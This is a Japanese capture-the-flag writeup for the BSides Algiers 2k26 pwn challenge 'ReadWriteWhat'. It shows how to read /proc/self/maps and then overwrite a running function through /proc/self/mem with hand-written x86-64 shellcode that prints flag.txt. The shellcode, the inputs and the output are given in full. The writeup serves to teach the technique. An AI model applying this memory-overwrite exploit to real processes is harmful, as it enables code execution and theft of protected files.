---
title: "/proc/self/mem を悪用｜BSides Algiers 2k26 ReadWriteWhat writeup"
slug: bsides-2k26-read-write-what
date: 2026-12-19
kind: writeup
field: security
summary: 好きなファイルを読み書きできる小さなエディタで、flag.txt だけが禁じられている問題。/proc/self/mem に書き込んで、実行中のコードそのものを書き換えてフラグを読むまでの記録。
comment: "flag.txt を禁じても、/proc/self/mem に書けたら意味がない。実行中のコードそのものを書き換えるの、何度やっても気持ちいい。"
draft: false
status: "🟢 公開中（2026/12/19）"
---

BSides Algiers 2k26 CTF の pwn の問題「ReadWriteWhat」の writeup。`/proc/self/mem` は、読み取り専用のページにも書き込めてしまう、という性質を使う。

> A tiny file editor. View any file, edit any file.
> Except the flag, of course.
>
> The flag is in `flag.txt`.

- 接続先: `nc pwn-readwritewhat.challenges.bsides.shellmates.club 11411`
- 配布物: `chall`（x86-64 ELF、PIE あり）・`main.c`
- タグ: pwn, procfs, shellcode
- フラグ: `shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}`

## 最初に見たもの

メニューは「1. View a file」「2. Edit a file」「3. Quit」。どちらもパス・オフセット・大きさ（または 16 進のデータ）を聞いてくる。

```c
static int open_file(int flags) {
    char path[128];
    read_line("Path: ", path, sizeof(path));
    if (strstr(path, "flag")) {            // 検査はこれだけ
        puts("Nope, not that one.");
        return -1;
    }
    int fd = open(path, flags);
    ...
}

static void edit_file(void) {
    ...
    int fd = open_file(O_WRONLY);
    unsigned long off = read_num("Offset: ");
    read_line("Data (hex): ", hex, sizeof(hex));
    ...
    lseek(fd, off, SEEK_SET);
    ssize_t w = write(fd, data, n);        // 好きな場所に好きなバイト列を書ける
    ...
}

int main(void) {
    ...
    for (;;) {
        menu();                            // ループのたびに呼ばれる
        switch (read_num("> ")) { ... }
    }
}
```

## 穴

メモリの破壊は無い。作りそのものが穴で、「`flag` という文字を含むパス以外は何でも読める・書ける」。

Linux には、自分自身のメモリをファイルとして見せる `/proc/self/mem` がある。ここへの `write` は**ページの保護を無視する**（読み取り専用のコードのページにも書ける。デバッガーがブレークポイントを置くのと同じ経路）。つまり、実行中の自分のコードを書き換えられる。

## 攻め方

### 1. 実行ファイルの置き場所を読む

PIE なので番地は毎回変わる。「View」で `/proc/self/maps` を読むと、そのプロセスのメモリの地図が出る。

```plain
5603989b2000-5603989b3000 r--p 00000000 00:22 34   /home/ctf/chall
5603989b3000-5603989b4000 r-xp 00001000 00:22 34   /home/ctf/chall
...
```

先頭の行の開始番地（`0x5603989b2000`）が実行ファイルの土台。

### 2. 上書きする関数を選ぶ

書き込みのあと必ず実行される場所がよい。`main` のループが毎回呼ぶ `menu` にした。

```plain
$ nm -n chall | grep -E ' t (menu)| T main'
000000000000175f t menu
00000000000017a6 T main
```

`menu` は `0x175f` から 0x47（71）バイト。

### 3. 機械語を組む

`open("flag.txt") → read → write(1) → exit` を手で組んだ（72 バイト）。`flag.txt` という文字列は機械語の末尾に置き、`lea rdi,[rip+0x38]` で指す。パスの検査は `Path:` の入力にしか掛からないので、機械語の中の `flag` は止められない。

```python
sc = bytes.fromhex(
    "488d3d38000000"     # lea rdi,[rip+0x38]   → "flag.txt"
    "31f6"               # xor esi,esi          → O_RDONLY
    "b802000000" "0f05"  # mov eax,2 ; syscall  → open
    "89c7"               # mov edi,eax          → fd
    "4881ec00010000"     # sub rsp,0x100
    "4889e6"             # mov rsi,rsp          → 読み込み先
    "ba00010000"         # mov edx,0x100
    "31c0" "0f05"        # xor eax,eax ; syscall → read
    "89c2"               # mov edx,eax          → 読めた長さ
    "bf01000000"         # mov edi,1
    "4889e6"             # mov rsi,rsp
    "b801000000" "0f05"  # mov eax,1 ; syscall  → write
    "31ff" "b83c000000" "0f05"   # exit(0)
) + b"flag.txt\x00"
```

72 バイトは `menu` より 1 バイト長く、`main` の先頭を 1 バイト潰す。`main` の先頭（関数の入口の命令）はもう二度と実行されないので問題ない。

### 4. 書き込む

「Edit」で次のように入れる。

- Path: `/proc/self/mem`
- Offset: 土台 + `0x175f`（`strtoul` なので 10 進でも 16 進でもよい）
- Data (hex): 上の機械語の 16 進

`Wrote 72 bytes.` と出たあと、ループが `menu()` を呼んだ瞬間に機械語が走る。

## 実行結果

```plain
base 0x5603989b2000
Wrote 72 bytes.
shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}
```

## 学び

- `/proc/self/maps` で番地が読め、`/proc/self/mem` で書ける。「好きなファイルを読み書きできる」は、Linux では「好きなメモリを読み書きできる」と同じ。
- `/proc/self/mem` への書き込みは、ページが書き込み禁止でも通る。
- 文字列の一致で危ないものを弾く作りは、別の経路（今回はメモリ）から同じことができると意味がない。
